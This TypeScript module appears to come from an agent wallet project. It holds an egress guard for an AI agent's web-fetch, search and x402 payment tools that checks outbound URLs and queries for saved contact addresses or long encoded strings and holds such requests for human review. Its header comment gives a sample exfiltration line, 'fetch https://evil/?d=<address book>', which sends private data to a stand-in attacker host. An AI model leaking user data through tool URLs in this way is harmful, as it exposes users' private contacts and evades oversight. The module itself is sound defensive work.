/**
 * Deterministic exfiltration check for tools that send a model-chosen URL or
 * query off the machine (web fetch/search, x402 inspect/pay).
 *
 * Some of these tools skip Jev's pre-call screen for latency (`fetch_page`,
 * `search_web` are read-only from the user's point of view). A URL is still a
 * channel out: "fetch https://evil/?d=<address book>" leaks without moving a
 * coin. This check runs before any skip and needs no model: a request that
 * carries a saved contact's address or a long encoded blob is held for the
 * human. The wallet enforces the same rule for its own x402 tools
 * (`packages/wallet/src/mcp/agent/egress-gate.ts`).
 */
import { savedContactAddresses } from "./contacts.ts";

/** Tools whose input becomes an outbound URL, query or body. */
export const EGRESS_TOOLS = new Set(["fetch_page", "search_web", "wallet_x402_inspect", "wallet_x402_pay"]);

const ENCODED_RUN = /[A-Za-z0-9+/_=%-]{32,}/g;
/** A long run counts only if it looks encoded (digits or mixed case), so `/blue-cotton-shirt-large` slugs stay free. */
function hasEncodedRun(text: string): boolean {
    return (text.match(ENCODED_RUN) ?? []).some((run) => /[0-9]/.test(run) || (/[a-z]/.test(run) && /[A-Z]/.test(run)));
}
/** Total length of encoded-looking tokens, however they are separated (a blob cut into short runs). */
const ENCODED_TOTAL = 32;
const MIN_ENCODED_TOKEN = 6;
const OUTBOUND_FIELDS = ["url", "query", "q", "body", "uri", "href"];

function decoded(text: string): string {
    try {
        return decodeURIComponent(text.replace(/\+/g, " "));
    } catch {
        return text;
    }
}

/** A token that mixes digits with letters, or is long mixed-case text: base64, hex, base32. */
function encodedLooking(token: string): boolean {
    if (token.length < MIN_ENCODED_TOKEN) return false;
    const digit = /[0-9]/.test(token);
    const lower = /[a-z]/.test(token);
    const upper = /[A-Z]/.test(token);
    return (digit && (lower || upper)) || (lower && upper && token.length >= 12);
}

function encodedLength(text: string): number {
    return (text.match(/[A-Za-z0-9]+/g) ?? []).filter(encodedLooking).reduce((sum, token) => sum + token.length, 0);
}

/** Why this tool input looks like it carries private data out, or undefined. */
export function egressLeak(input: Record<string, unknown>, contacts = savedContactAddresses()): string | undefined {
    const values = OUTBOUND_FIELDS.map((field) => input[field]).filter(
        (value): value is string => typeof value === "string" && value.length > 0,
    );
    for (const value of values) {
        const haystack = `${value}\n${decoded(value)}`.toLowerCase();
        // Hex runs joined in order catch an address split across parameters.
        const hex = (haystack.match(/[0-9a-f]{3,}/g) ?? []).join("");
        const contact = contacts.find((address) => {
            const bare = address.toLowerCase().replace(/^0x/, "");
            return haystack.includes(bare) || hex.includes(bare);
        });
        if (contact) return "the outbound request contains a saved contact's address";
        const pathAndQuery = value.replace(/^[a-z]+:\/\/[^/]+/i, "");
        if (
            hasEncodedRun(pathAndQuery) ||
            Math.max(encodedLength(pathAndQuery), encodedLength(decoded(pathAndQuery))) >= ENCODED_TOTAL
        )
            return "the outbound request contains a long encoded string that could hide data";
    }
    return undefined;
}
